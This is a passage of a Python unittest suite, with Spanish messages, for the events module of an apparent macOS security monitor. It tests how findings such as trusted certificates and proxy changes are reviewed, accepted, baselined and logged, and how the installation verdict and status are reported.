        self.reconcile([ALERT, WARNING, CHANGE])
        orders = (["review", ALERT_KEY], ["review", CHANGE_KEY], ["accept", WARNING_KEY], ["ack"])
        real_append = Store.append

        def fail_on_the_log(store, name, text):
            if name == "events.jsonl":
                raise PermissionError("events.jsonl: no se puede escribir")
            real_append(store, name, text)

        before = self.files()
        for order in orders:
            with self.subTest(order), mock.patch.object(Store, "append", fail_on_the_log):
                self.assertEqual(self.run_inside(*order), (3, "events.py: events.jsonl: no se puede escribir\n"))
                self.assertEqual(self.files(), before)
        (self.data / "events.jsonl").unlink()
        (self.data / "events.jsonl").mkdir()
        entries, status = self.open_json(), self.status()
        for order in orders:
            with self.subTest(order, how="folder"):
                self.assertEqual(len(self.run_events(*order, code=3).stderr.decode().splitlines()), 1)
                self.assertEqual((self.open_json(), self.status(), self.read_json("reviewed.json")), (entries, status, {}))

    def test_the_log_is_not_needed_when_there_is_nothing_to_note(self):
        self.reconcile([WARNING])
        self.run_events("review", WARNING_KEY)
        (self.data / "events.jsonl").unlink()
        self.run_events("ack")
        self.run_events("review", WARNING_KEY)
        self.assertFalse((self.data / "events.jsonl").exists())

    def test_the_note_goes_before_the_mark(self):
        """Si el proceso muere en medio, la nota se repite. Al revés, faltaría en la historia para siempre."""
        self.reconcile([ALERT, CHANGE])
        with mock.patch.object(events, "mark_reviewed", side_effect=KeyboardInterrupt):
            for order, key in ((["review", ALERT_KEY], ALERT_KEY), (["ack"], CHANGE_KEY)):
                with self.subTest(order), self.assertRaises(KeyboardInterrupt):
                    self.run_inside(*order)
                self.assertEqual(self.notes()[-1], (self.REVIEWED, key))
        self.assertEqual(self.status()["unreviewed"], 2)

    def test_accept_leaves_only_its_note(self):
        """Aceptar no hace que algo se deje de ver: si ya no se ve, se arregló."""
        self.reconcile([WARNING])
        before = self.open_json()[WARNING_KEY]
        self.run_events("accept", WARNING_KEY)
        self.assertEqual(self.open_json(), {WARNING_KEY: {**before, "reviewed": True}})
        self.reconcile([])
        self.assertEqual(self.last_title(), "Ya no está: " + WARNING[4])


CERT = finding("aviso", 13, "custom_trust_cert", "mkcert", "Esta Mac confía en un certificado", "mkcert")
CERT_KEY = key_of(13, "custom_trust_cert", "mkcert")
YARN = finding("aviso", 10, "yarn_uncovered", "yarn", "Tienes yarn, que todavía no está protegido", "yarn")
YARN_KEY = key_of(10, "yarn_uncovered", "yarn")
GUARD = finding("aviso", 10, "npm_guard_missing", "npm-guard", "La Terminal ya no revisa los paquetes", "~/.zshrc")
GUARD_KEY = key_of(10, "npm_guard_missing", "npm-guard")
PROXY = finding("alerta", 13, "network_changed", "proxy", "Cambió la configuración de red: proxy", "127.0.0.1:9090")
PROXY_KEY = key_of(13, "network_changed", "proxy")


class TrustedCertificateTest(EventsCase):
    """Desde la 1.2.0 el aviso dice cuándo se creó cada certificado. Lo revisado antes no vuelve por eso."""

    TITLE = "Esta Mac confía en un certificado que alguien agregó"

    def certificate(self, subject, detail):
        return finding("aviso", 13, "custom_trust_cert", subject, self.TITLE, detail)

    def test_it_is_compared_with_the_text_of_1_1_0(self):
        end = "Con un certificado así se pueden leer y falsificar sitios seguros."
        for name, hashes, shown in (
            ("mkcert ana@mac", "A1B2", "A1B2"), ("Proxy CA", "FFFF 0000", "FFFF 0000"), ("", "", "desconocida"),
            ("a\tb", "A1B2", "b"),  # con un tabulador en el nombre se cortaba así
            ("token=ghp_" + "a" * 36, "A1B2", "A1B2"), ("x" * 70000, "A1B2", "A1B2"), ("\ud83d «»\n", "A1", "A1"),
        ):
            subject = f"CERT usuario\t{name}\t{hashes}"
            before = f"«{name.split(chr(9))[0]}», agregado como usuario. Huella SHA-256: {shown}. {end}"
            with self.subTest(name[:20]):
                old = events.Finding("aviso", 13, "otro_aviso", subject, self.TITLE, before, "")
                for detail in (before, "«x». Se creó el 3 de marzo de 2026.", ""):
                    new = old._replace(code="custom_trust_cert", detail=detail)
                    self.assertEqual(events.content_digest(new), events.content_digest(old))
                # Con otra huella es otro hallazgo, diga lo que diga el texto.
                self.assertNotEqual(*(key_of(13, "custom_trust_cert", one) for one in (subject, subject + "9")))

    def test_its_new_text_is_kept_without_warning_again(self):
        subject = "CERT administrador\tmkcert\tA1B2"
        key = key_of(13, "custom_trust_cert", subject)
        self.reconcile([self.certificate(subject, "No se pudo leer cuándo se creó.")], sections="13")
        self.run_events("review", key)
        before = self.log()
        self.reconcile([self.certificate(subject, "Se creó el 3 de marzo de 2026.")], sections="13")
        entry = self.open_json()[key]
        self.assertEqual((entry["detail"], entry["reviewed"]), ("Se creó el 3 de marzo de 2026.", True))
        self.assertEqual(self.log(), before)

    def test_another_subject_is_compared_as_always(self):
        for subject in ("mkcert", "CERT usuario\tmkcert", "NET x\ty\tz"):
            one, two = (events.Finding("aviso", 13, "custom_trust_cert", subject, "x", text, "") for text in ("a", "b"))
            self.assertNotEqual(events.content_digest(one), events.content_digest(two), subject)


class BaselineSavedTest(EventsCase):
    """Lo revisado que pasa a la línea base no se vuelve a encontrar, y sigue ahí: el registro no dice que ya no está."""

    HIDDEN, GONE = "Ya no se avisa, porque lo aceptaste: ", "Ya no está: "

    def check(self, *findings, **options):
        self.reconcile(findings, sections=WHOLE, full=True, **options)

    def save_with(self, *findings, order="review"):
        """La persona ya revisó eso, y la vigilancia guardó la línea base."""
        self.check(*findings)
        for item in findings:
            self.run_events(order, key_of(int(item[1]), *item[2:4]))
        self.check(*findings)
        self.run_events("baseline-saved")

    def ends(self, key):
        return [event["title"] for event in self.logged(key) if event["state"] == "resolved"]

    def test_what_was_reviewed_in_any_way_is_hidden_and_not_gone(self):
        for item, key, order in ((CERT, CERT_KEY, "accept"), (CERT, CERT_KEY, "review"), (PROXY, PROXY_KEY, "review")):
            with self.subTest(item[2], order=order):
                self.use_folder(item[2] + order)
                self.save_with(item, order=order)
                self.reconcile([], sections="1,2,4")  # una rápida no mira esa sección
                self.assertEqual(self.ends(key), [])
                self.check()
                end = self.logged(key)[-1]
                self.assertEqual((end["title"], end["state"], end["level"], end["detail"]),
                                 (self.HIDDEN + item[4], "resolved", item[0], item[5]))
                self.assertEqual([event["state"] for event in self.logged(key)], ["open", "point", "resolved"])
                self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))
                self.assertEqual([list(event) for event in self.log()], [EVENT_FIELDS] * len(self.log()))

    def test_what_is_still_found_was_not_hidden(self):
        """La línea base no guarda eso: si después ya no se ve, es que se quitó."""
        self.check(GUARD, CERT)
        before = self.open_json()[GUARD_KEY]
        self.save_with(GUARD, CERT)
        self.check(GUARD)
        self.assertEqual((self.ends(CERT_KEY), self.ends(GUARD_KEY)), ([self.HIDDEN + CERT[4]], []))
        self.assertEqual(self.open_json(), {GUARD_KEY: {**before, "reviewed": True}})
        self.check()
        self.assertEqual(self.ends(GUARD_KEY), [self.GONE + GUARD[4]])

    def test_a_warning_that_no_longer_exists_was_not_solved(self):
        """Desde la 1.2.0 nada avisa que «yarn todavía no está protegido». Quien lo aceptó puede tener yarn todavía."""
        for order in ("accept", "review"):
            for saved in (False, True):
                with self.subTest(order=order, saved=saved):
                    self.use_folder(f"{order} {saved}")
                    self.check(YARN, GUARD)
                    self.run_events(order, YARN_KEY)
                    self.run_events(order, GUARD_KEY)
                    if saved:  # y se volvió a encontrar después
                        self.run_events("baseline-saved")
                    self.check(YARN, GUARD)
                    self.check()
                    self.assertEqual(self.ends(YARN_KEY), [self.HIDDEN + YARN[4]])
                    self.assertEqual(self.ends(GUARD_KEY), [self.GONE + GUARD[4]])
                    self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))
        self.use_folder("sin aceptar")
        self.check(YARN)
        self.check()
        self.assertEqual(self.ends(YARN_KEY), [self.GONE + YARN[4]])

    def test_a_change_loses_the_mark(self):
        other = (*CERT[:5], "otro certificado", CERT[6])
        for shown in ([other], [other, CERT]):  # tampoco vuelve si después dice otra vez lo de antes
            for blocked in ("", "13"):
                with self.subTest(len(shown), blocked=blocked):
                    self.use_folder(f"cambia {len(shown)} {blocked}")
                    self.save_with(CERT)
                    for item in shown:
                        self.check(item, blocked=blocked)
                    self.check()
                    self.assertEqual(self.ends(CERT_KEY), [self.GONE + CERT[4]])

    def test_a_section_that_could_not_be_checked_keeps_the_mark(self):
        damaged = finding("aviso", 13, "damaged_browser_file", "x")
        cut = encode([CERT])[:-5]
        for name, item, key, look in (
            ("no se vio", CERT, CERT_KEY, lambda: self.check(blocked="13")),
            ("sin la línea base", CERT, CERT_KEY, lambda: self.check(CERT, blocked="13")),  # se ve otra vez, por no leerla
            ("no se entendió", CERT, CERT_KEY,
             lambda: self.run_events("reconcile", "--sections", WHOLE, "--full", stdin=cut, code=3)),
            ("archivo dañado", PROXY, PROXY_KEY, lambda: self.check(damaged)),
        ):
            with self.subTest(name):
                self.use_folder(name)
                self.save_with(item)
                look()
                self.assertEqual((self.ends(key), key in self.open_json()), ([], True))
                self.check()
                self.assertEqual(self.ends(key), [self.HIDDEN + item[4]])

    def test_what_it_keeps_does_not_come_back_when_it_cannot_be_read(self):
        """Sin ella se vuelve a encontrar lo que guarda. Abrirlo diría que es nuevo y, después, que ya no está."""
        unread = finding("aviso", 13, "blocked", "la línea base", "No se pudo leer la línea base")
        unread_key = key_of(13, "blocked", "la línea base")
        seen = finding("aviso", 13, "proxy_configured", "proxy", "Tu tráfico de internet pasa por un proxy")
        for item in (CERT, seen):
            key = key_of(13, *item[2:4])
            with self.subTest(item[2]):
                self.use_folder(item[2])
                self.save_with(item)
                self.check()
                before = self.logged(key)
                self.check(unread, item, blocked="13")
                self.assertEqual((list(self.open_json()), self.logged(key)), ([unread_key], before))
                self.assertEqual((self.status()["state"], self.status()["unchecked"]), ("change", [13]))
                self.check()
                self.assertEqual((self.open_json(), self.logged(key)), ({}, before))

                # Lo que la persona no conoce se dice igual.
                other = (*item[:5], "otro", item[6])
                self.check(unread, other, blocked="13")
                self.assertFalse(self.open_json()[key]["reviewed"])
                self.check(other)
                self.assertFalse(self.open_json()[key]["reviewed"])

    def test_a_proxy_on_another_port_leaves_its_trace(self):
        """Para saber si ya se revisó, otro puerto es lo mismo. Pero no es el que guarda la línea base."""
        unread = finding("aviso", 13, "blocked", "la línea base", "No se pudo leer la línea base")
        accepted, other = (
            finding("aviso", 13, "proxy_configured", "proxy", "Tu tráfico de internet pasa por un proxy",
                    f"Proxy configurado: HTTP=127.0.0.1:{port}.") for port in (9090, 6666))
        key = key_of(13, "proxy_configured", "proxy")
        self.save_with(accepted)
        self.check()
        before = self.logged(key)
        self.check(unread, accepted, blocked="13")
        self.assertEqual(self.logged(key), before)
        self.check(unread, other, blocked="13")
        self.assertEqual([(event["state"], event["detail"]) for event in self.logged(key)[len(before):]], [("open", other[5])])
        entry = self.open_json()[key]
        self.assertEqual((entry["detail"], entry["reviewed"]), (other[5], True))

    def test_what_was_reviewed_and_returns_is_open_if_the_baseline_was_read(self):
        self.save_with(CERT)
        self.check()
        self.check(CERT, blocked="13")  # lo que no se pudo mirar es otra cosa
        self.assertTrue(self.open_json()[CERT_KEY]["reviewed"])

    def test_only_what_is_open_and_reviewed_is_marked(self):
        ended = finding("alerta", 13, "remote_access_enabled", "22", "Se encendió el acceso remoto")
        info = finding("info", 10, "firefox_uncovered", "firefox")
        self.reconcile([ended], sections="13")
        self.reconcile([ALERT, WARNING, CHANGE, info], sections=WHOLE)
        before = self.files()
        self.run_events("baseline-saved")
        self.assertEqual(self.files(), before)  # la que terminó sin que nadie la revise sigue como estaba
        self.run_events("review", ALERT_KEY)
        reviewed = self.open_json()
        self.run_events("baseline-saved")
        self.assertEqual({key for key, entry in self.open_json().items() if entry != reviewed[key]}, {ALERT_KEY})
        self.check()
        self.assertEqual(self.ends(WARNING_KEY), [self.GONE + WARNING[4]])
        self.assertEqual(self.ends(key_of(13, "remote_access_enabled", "22")), [ENDED + ended[4]])

    def test_it_changes_nothing_else(self):
        self.check(CERT)
        self.run_events("review", CERT_KEY)
        before = self.files()
        self.run_events("baseline-saved")
        after = self.files()
        self.assertEqual([name for name in after if after[name] != before[name]], ["open.json"])

    def test_the_status_says_it_at_once(self):
        """La persona acaba de terminar la instalación: el ícono no puede esperar a la próxima revisión para decirlo."""
        (self.data / "baseline.txt").unlink()
        self.check(CERT)
        self.run_events("review", CERT_KEY)
        before = self.status()
        self.assertEqual(before["state"], "setup")
        Store(str(self.data)).write("baseline.txt", "")
        self.run_events("baseline-saved")
        self.assertEqual({**self.status(), "state": "setup", "message": before["message"]}, before)
        self.assertEqual((self.status()["state"], self.status()["message"]), ("ok", "Todo limpio"))

    def test_if_it_fails_everything_ends_as_always(self):
        self.check(CERT)
        self.run_events("review", CERT_KEY)
        good = (self.data / "open.json").read_text()
        (self.data / "open.json").write_text("{")
        before = self.files()
        self.assertEqual(len(self.run_events("baseline-saved", code=3).stderr.decode().splitlines()), 1)
        self.assertEqual(self.files(), before)
        (self.data / "open.json").write_text(good)
        self.check()
        self.assertEqual(self.ends(CERT_KEY), [self.GONE + CERT[4]])

    def test_long_title_is_cut(self):
        self.save_with((*CERT[:4], "x" * 5000, *CERT[5:]))
        self.check()
        self.assertEqual([len(title) for title in self.ends(CERT_KEY)], [4000])

    def test_the_open_file_of_the_previous_version_is_read_the_same(self):
        self.check(CERT)
        self.run_events("review", CERT_KEY)
        old = self.open_json()
        self.assertEqual(set(old[CERT_KEY]), {*EVENT_FIELDS, "code", "digest", "reviewed"})  # la forma de la 1.1.0
        self.run_events("baseline-saved")
        (mark,) = set(self.open_json()[CERT_KEY]) - set(old[CERT_KEY])
        for value in (False, None, 1, "true", []):  # lo que ponga ahí otro programa no la daña
            with self.subTest(value=value):
                (self.data / "open.json").write_text(json.dumps({CERT_KEY: {**old[CERT_KEY], mark: value}}))
                self.check(CERT, blocked="13")
                self.assertEqual((self.open_json(), self.status()["incomplete"]), (old, False))
        self.check()
        self.assertEqual(self.ends(CERT_KEY), [self.GONE + CERT[4]])


class VerdictTest(EventsCase):
    """La respuesta para terminar la instalación."""

    def verdict(self, since=0, code=0):
        return self.run_events("verdict", str(since), code=code).stdout.decode()

    def test_one_word_for_each_state(self):
        blocked = finding("aviso", 6, "blocked", "~/x")
        failed = finding("info", 1, "check_failed", "check_network")
        for findings, sections, word in (
            ([], "", "clean"),
            ([CHANGE], "", "clean"),
            ([WARNING, CHANGE], "", "warning"),
            ([WARNING, blocked], "6", "incomplete"),
            ([failed], "1", "incomplete"),
            ([ALERT, WARNING, blocked], "6", "alert"),
        ):
            with self.subTest(word, findings=len(findings)):
                self.use_folder(f"{word} {len(findings)}")
                self.reconcile(findings, blocked=sections, full=True)
                self.assertEqual(self.verdict(), f"{word}\n")

    def test_reviewed_alert_still_counts(self):
        self.reconcile([ALERT], full=True)
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.verdict(), "alert\n")
        self.reconcile([], full=True)
        self.assertEqual(self.verdict(), "clean\n")

    def test_reviewed_alert_that_can_be_yours_does_not_count(self):
        """La persona dijo que fue ella. Sin eso, una política de su trabajo no dejaría terminar nunca la instalación."""
        for start in ("Si lo pusiste tú", "Si lo hiciste tú"):
            with self.subTest(start):
                self.use_folder(start)
                yours = finding(subject="mía", action=f"{start} o es de tu trabajo, márcalo como revisado. Si no, …")
                key = key_of(6, "unpacked_extension", "mía")
                self.reconcile([yours], full=True)
                self.assertEqual(self.verdict(), "alert\n")  # nadie la revisó
                self.run_events("review", key)
                self.assertEqual(self.verdict(), "clean\n")
                self.reconcile([yours], full=True)
                self.assertEqual(self.verdict(), "clean\n")

                self.reconcile([yours, ALERT], full=True)  # junto a otra que no puede ser suya
                self.assertEqual(self.verdict(), "alert\n")
                self.run_events("review", ALERT_KEY)
                self.assertEqual(self.verdict(), "alert\n")
                self.reconcile([yours, WARNING], full=True)
                self.assertEqual(self.verdict(), "warning\n")

                changed = finding(subject="mía", detail="Carpeta /otra", action=yours[-1])
                self.reconcile([changed], full=True)
                self.assertEqual(self.verdict(), "alert\n")
                self.run_events("review", key)
                self.assertEqual(self.verdict(), "clean\n")

    def network(self, value, **changes):
        fields = dict(section=13, code="network_changed", subject="proxy", title="Cambió la configuración de red: proxy",
                      detail=f"Antes: ninguno. Ahora: {value}.\nHuella: {hashlib.sha256(value.encode()).hexdigest()[:12]}.",
                      action="Si lo hiciste tú, …")
        return finding(**{**fields, **changes})

    def check(self, findings):
        self.reconcile(findings, sections=ALL + ",13", full=True)

    def test_reviewed_network_change_is_remembered(self):
        """Proxyman pone su proxy al abrirse y lo quita al cerrarse: el ícono se pondría rojo cada día por algo conocido."""
        tool = self.network("127.0.0.1:9090")
        key = key_of(13, "network_changed", "proxy")
        self.check([tool])
        self.run_events("review", key)
        for _ in range(2):
            self.check([])
            self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))
            self.check([tool])
            self.assertTrue(self.open_json()[key]["reviewed"])  # la app avisa de todo lo que no esté revisado
            self.assertEqual((self.status()["state"], self.verdict()), ("ok", "clean\n"))
        self.assertEqual([event["state"] for event in self.logged(key)],
                         ["open", "point", "resolved", "open", "resolved", "open"])

        self.check([])
        self.check([self.network("127.0.0.1:9191")])
        self.assertFalse(self.open_json()[key]["reviewed"])
        self.assertEqual((self.status()["state"], self.verdict()), ("alert", "alert\n"))

    def test_remembered_change_does_not_hide_another_one(self):
        """Quien pone otro proxy un rato y después deja el conocido no apaga el rojo que nadie revisó."""
        tool, other = self.network("127.0.0.1:9090"), self.network("6.6.6.6:80")
        key = key_of(13, "network_changed", "proxy")
        for between in ([], [[]]):  # justo después, o después de un rato sin ninguno
            with self.subTest(between):
                self.use_folder(f"entre {len(between)}")
                self.check([tool])
                self.run_events("review", key)
                for findings in ([other], *between, [tool]):
                    self.check(findings)
                    self.assertEqual(self.status()["state"], "alert")
                self.assertFalse(self.open_json()[key]["reviewed"])

    def test_the_other_alerts_are_not_remembered(self):
        tool = self.network("127.0.0.1:9090")
        for name, alert, reviewed_when in (
            ("remoto", self.network("22", code="remote_access_enabled", subject="22"), "open"),
            ("extensión", finding(action="Si lo pusiste tú, …"), "open"),
            ("sin revisar", tool, None),
            ("revisada cuando ya no se veía", tool, "resolved"),  # eso ya se resolvió: si vuelve, es otra vez
        ):
            with self.subTest(name):
                self.use_folder(name)
                key = key_of(int(alert[1]), *alert[2:4])
                for state, findings in (("open", [alert]), ("resolved", [])):
                    self.check(findings)
                    if state == reviewed_when:
                        self.run_events("review", key)
                self.check([alert])
                self.assertFalse(self.open_json()[key]["reviewed"])
                self.assertEqual((self.status()["state"], self.verdict()), ("alert", "alert\n"))

    def test_only_the_beginning_makes_it_yours(self):
        """Lo demás lo dice el que lo lee: «Haz esto ahora» no se calla porque más abajo hable de la persona."""
        for action in ("Haz esto ahora: … Si lo pusiste tú, …", "Si lo abriste tú, …", " Si lo hiciste tú, …", ""):
            with self.subTest(action):
                self.use_folder(f"acción {len(action)}")
                self.reconcile([finding(action=action, title="Si lo hiciste tú", detail="Si lo pusiste tú")], full=True)
                self.run_events("review", ALERT_KEY)
                self.assertEqual(self.verdict(), "alert\n")

    def test_accepted_warning_does_not_count_unless_something_was_not_seen(self):
        blocked = finding("aviso", 6, "blocked", "~/x")
        self.reconcile([WARNING], full=True)
        self.run_events("accept", WARNING_KEY)
        self.assertEqual(self.verdict(), "clean\n")
        self.reconcile([blocked], blocked="6", full=True)
        self.run_events("review", key_of(6, "blocked", "~/x"))
        self.assertEqual(self.verdict(), "incomplete\n")

    def test_waits_for_a_full_check_after_that_moment(self):
        self.assertEqual(self.verdict(), "waiting\n")
        now = events.local_time()
        self.run_inside("reconcile", "--sections", ALL, "--full", stdin=encode([ALERT]), now=now)
        self.reconcile([ALERT])  # una rápida no cuenta
        self.assertEqual(self.verdict(int(now.timestamp())), "waiting\n")
        self.assertEqual(self.verdict(int(now.timestamp()) - 1), "alert\n")

    def test_damaged_state_is_incomplete(self):
        self.reconcile([], full=True)
        (self.data / "open.json").write_text("{")
        self.assertEqual(self.verdict(code=3), "incomplete\n")


class StatusTest(EventsCase):
    def test_state_precedence(self):
        for findings, baseline, state in (
            ([], True, "ok"),
            ([WARNING], True, "change"),
            ([CHANGE], False, "setup"),
            ([CHANGE, WARNING, ALERT], False, "alert"),
        ):
            with self.subTest(state):
                Store(str(self.data)).write("baseline.txt", "")
                if not baseline:
                    (self.data / "baseline.txt").unlink()
                self.reconcile(findings)
                self.assertEqual(self.status()["state"], state)

    def test_message_and_count(self):
        self.reconcile([], sections=WHOLE)
        self.assertEqual(self.status()["message"], "Todo limpio")
        self.reconcile([ALERT])
        self.assertEqual(self.status()["message"], "1 alerta sin revisar")
        self.reconcile([ALERT, WARNING, finding("aviso", subject="z"), CHANGE])
        self.assertEqual(self.status()["message"], "1 alerta, 2 avisos y 1 cambio sin revisar")
        self.assertEqual(self.status()["unreviewed"], 4)

    def test_fields_and_version(self):
        self.reconcile([])
        status = self.status()
        self.assertEqual(
            list(status),
            ["state", "ts", "full_ts", "message", "unreviewed", "fda", "version", "incomplete", "unchecked"])
        self.assertIs(status["incomplete"], False)
        self.assertEqual(status["version"], (ROOT / "VERSION").read_text().strip())
        self.assertIsNone(status["full_ts"])

    def test_fda_is_kept_if_not_given(self):
        for given, expected in ((None, None), ("1", True), (None, True), ("0", False), (None, False), ("unknown", None),
                                (None, None), ("1", True), ("unknown", None)):
            self.reconcile([], fda=given)
            self.assertIs(self.status()["fda"], expected)

    def test_only_a_full_check_updates_full_ts(self):
        now = events.local_time()
        later = now + timedelta(seconds=10)
        self.run_inside("reconcile", "--sections", ALL, "--full", now=now)
        self.run_inside("reconcile", "--sections", ALL, now=later)
        status = self.status()
        self.assertEqual(datetime.fromisoformat(status["full_ts"]), now.replace(microsecond=0))
        self.assertEqual(datetime.fromisoformat(status["ts"]), later.replace(microsecond=0))

    def test_test_alert_does_not_make_the_watcher_look_alive(self):
        now = events.local_time() - timedelta(hours=1)
        self.run_inside("reconcile", "--sections", ALL, "--full", now=now)
        before = self.status()
        self.reconcile([finding(section=0, code="test")], sections="0")
        status = self.status()
        self.assertEqual((status["state"], status["unreviewed"]), ("alert", 1))
        self.assertEqual(status["message"], "1 alerta sin revisar")
        self.assertEqual((status["ts"], status["full_ts"]), (before["ts"], before["full_ts"]))
        self.reconcile([finding(section=0, code="test")], sections="0,1")
        self.assertNotEqual(self.status()["ts"], before["ts"])

    def test_user_actions_keep_the_check_times(self):
        self.run_inside(
            "reconcile", "--sections", ALL, "--full", stdin=encode([ALERT, WARNING, CHANGE]),
            now=events.local_time() - timedelta(minutes=3),
        )
        before = self.status()
        for args, left in ((["review", ALERT_KEY], 2), (["accept", WARNING_KEY], 1), (["ack"], 0), (["clear"], 0)):
            self.run_events(*args)
            status = self.status()
            self.assertEqual((status["ts"], status["full_ts"]), (before["ts"], before["full_ts"]))
            self.assertEqual(status["unreviewed"], left)


class LogTest(EventsCase):
    def clean_check(self, now):
        self.assertEqual(self.run_inside("reconcile", "--sections", ALL, "--full", now=now)[0], 0)

    def test_clean_checks_are_grouped(self):
        start = datetime(2026, 12, 22, 7, 0).astimezone()
        for number in range(22):
            self.clean_check(start + timedelta(minutes=5 * number))
        (event,) = self.log()
        self.assertEqual((event["level"], event["state"], event["count"]), ("limpio", "point", 22))
        self.assertEqual(event["title"], "22 revisiones completas desde las 07:00")
        self.assertEqual(datetime.fromisoformat(event["ts"]), start)
        self.assertEqual(datetime.fromisoformat(event["until"]), start + timedelta(minutes=105))

    def test_clean_group_ends_with_the_day_or_another_event(self):
        start = datetime(2026, 12, 22, 23, 50).astimezone()
        self.clean_check(start)
        self.clean_check(start + timedelta(minutes=15))
        self.run_inside("add", "info", "Hola", "", "", now=start + timedelta(minutes=16))
        self.clean_check(start + timedelta(minutes=20))
        self.assertEqual([event["count"] for event in self.log()], [1, 1, None, 1])
        self.assertEqual(self.log()[0]["title"], "1 revisión completa desde las 23:50")

    def test_only_clean_full_checks_are_grouped(self):
        self.reconcile([])
        self.reconcile([], full=True, blocked="6")
        self.assertFalse((self.data / "events.jsonl").exists())
        self.reconcile([ALERT], full=True)
        self.assertEqual(len(self.log()), 1)
        self.run_events("review", ALERT_KEY)
        self.reconcile([ALERT], full=True)
        self.assertEqual(self.states(), ["open", "point"])  # la alerta sigue ahí, aunque esté revisada
        self.reconcile([WARNING], full=True)
        self.run_events("accept", WARNING_KEY)
        self.reconcile([WARNING], full=True)
        self.assertEqual(self.log()[-1]["level"], "limpio")

    def test_add(self):
        self.run_events("add", "actualizacion", "Hay una versión nueva", "--token=abc", "Pídesela a tu agente")
        (event,) = self.log()
        self.assertEqual((event["level"], event["state"]), ("actualizacion", "point"))
        self.assertEqual((event["detail"], event["action"]), ("--token=<oculto>", "Pídesela a tu agente"))

    def test_clear_keeps_open_alert(self):
        self.reconcile([ALERT])
        before = self.open_json()
        self.run_events("clear")
        (event,) = self.log()
        self.assertRegex(event["title"], r"^Registro borrado el \d\d/\d\d/\d{4} a las \d\d:\d\d$")
        self.assertEqual(self.open_json(), before)
        self.assertEqual(self.status()["state"], "alert")

    def test_export_copies_the_log(self):
        self.reconcile([ALERT])
        target = self.tmp / "mi registro.jsonl"
        target.write_text("viejo y más largo" * 100)
        self.run_events("export", str(target))
        self.assertEqual(target.read_bytes(), (self.data / "events.jsonl").read_bytes())

    def test_export_has_what_is_open_and_was_cleared(self):
        self.reconcile([ALERT, WARNING])
        opened = self.log()
        self.run_events("clear")
        self.reconcile([ALERT, WARNING, finding(subject="nueva")])
        target = self.tmp / "copia.jsonl"
        self.run_events("export", str(target))
        lines = [json.loads(line) for line in target.read_text().splitlines()]
        self.assertEqual(lines, [*opened, *self.log()])  # cada cosa una vez, y con la forma del registro
        # Una lista dañada no impide guardar el registro.
        (self.data / "open.json").write_text("{")
        self.run_events("export", str(target))
        self.assertEqual(target.read_bytes(), (self.data / "events.jsonl").read_bytes())

    def test_export_does_not_follow_links(self):
        victim = self.tmp / "victim"
        victim.write_text("original")
        os.symlink(victim, self.tmp / "link")
        self.run_events("export", str(self.tmp / "link"), code=3)
        self.assertEqual(victim.read_text(), "original")

    def old_line(self, number, days=0, size=0):
        ts = (events.local_time() - timedelta(days=days)).isoformat(timespec="seconds")
        return json.dumps({"id": str(number), "ts": ts, "title": "x" * size}) + "\n"

    def test_rotation(self):
        self.assertEqual((events.LOG_MAX, events.LOG_KEEP), (5 * 1024 * 1024, 4 * 1024 * 1024))
        path = self.data / "events.jsonl"
        # Con los límites reales, esta prueba pasaría de 64 MB de memoria.
        with mock.patch.object(events, "LOG_MAX", 50_000), mock.patch.object(events, "LOG_KEEP", 40_000):
            path.write_text("".join(self.old_line(number, size=1000) for number in range(45)))
            self.run_inside("add", "info", "Cabe", "", "")
            self.assertEqual(len(self.log()), 46)
            path.write_text("".join(self.old_line(number, size=1000) for number in range(60)))
            self.assertEqual(self.run_inside("reconcile", "--sections", ALL, stdin=encode([ALERT])), (0, ""))
        self.assertLessEqual(path.stat().st_size, 40_000)
        self.assertGreater(path.stat().st_size, 38_000)
        log = self.log()
        self.assertEqual((log[-1]["key"], log[-2]["id"]), (ALERT_KEY, "59"))

    def test_events_older_than_90_days_are_dropped(self):
        lines = [self.old_line(1, days=100), "basura\n", self.old_line(2, days=91), self.old_line(3, days=89)]
        (self.data / "events.jsonl").write_text("".join(lines))
        self.reconcile([ALERT])
        self.assertEqual([event["id"] for event in self.log()][:-1], ["3"])

    def test_event_after_a_half_written_line_is_not_lost(self):
        (self.data / "events.jsonl").write_text(self.old_line(1) + '{"id": "2", "ts')
        self.reconcile([ALERT])
        lines = (self.data / "events.jsonl").read_text().split("\n")
        self.assertEqual(json.loads(lines[2])["key"], ALERT_KEY)

    def test_oversized_log_starts_again(self):
        (self.data / "events.jsonl").write_text(self.old_line(1, size=9000))
        with mock.patch.object(store_module, "MAX_BYTES", 8000):
            code, _ = self.run_inside("reconcile", "--sections", ALL, stdin=encode([ALERT]))
        self.assertEqual(code, 0)
        note, alert = self.log()
        self.assertEqual((note["level"], alert["key"]), ("info", ALERT_KEY))


class UntrustedDataTest(EventsCase):
    def test_corrupt_lines_are_ignored(self):
        for garbage in ("", "{", "[]", "null", "7", '"x"', "[" * 100_000, '{"a": {"level": []}}', "\0\0"):
            with self.subTest(garbage[:20]):
                for name in ("events.jsonl", "open.json", "status.json", "reviewed.json", "config.json"):
                    (self.data / name).write_text(garbage)
                self.reconcile([ALERT], full=True, code=3)
                self.assertEqual(set(self.open_json()), {ALERT_KEY, LOST_KEY})
                self.assertEqual(self.status()["state"], "alert")
                self.run_events("ack")
                self.run_events("review", ALERT_KEY)
                self.reconcile([], full=True)
                self.assertEqual(self.status()["state"], "ok")

    def test_damaged_bytes_are_ignored(self):
        for name in ("events.jsonl", "open.json", "status.json", "reviewed.json", "config.json"):
            (self.data / name).write_bytes(b"\xff\xfe\n")
        self.reconcile([ALERT], full=True, code=3)
        self.assertEqual(self.status()["state"], "alert")

    def test_damaged_entry_does_not_lose_the_others(self):
        self.reconcile([ALERT, WARNING])
        good = self.open_json()
        for field, value in (
            ("level", "x"), ("level", []), ("section", "6"), ("section", True), ("title", None), ("ts", "ayer"),
            ("reviewed", 1), ("digest", {}), ("key", "otra"), ("state", "otro"), ("title", "x" * 4001),
            ("digest", "a" * 15), ("digest", "A" * 16), ("digest", "a" * 16 + "\n"), ("id", ""), ("id", "x" * 65),
            ("title", ""),
        ):
            with self.subTest(field=field, value=str(value)[:10]):
                damaged = {**good, ALERT_KEY: {**good[ALERT_KEY], field: value}, "x": None}
                (self.data / "open.json").write_text(json.dumps(damaged))
                self.reconcile([], sections="1", code=3)
                entries = self.open_json()
                self.assertEqual(entries.pop(LOST_KEY)["code"], "pending_lost")
                self.assertEqual(entries, {WARNING_KEY: good[WARNING_KEY]})

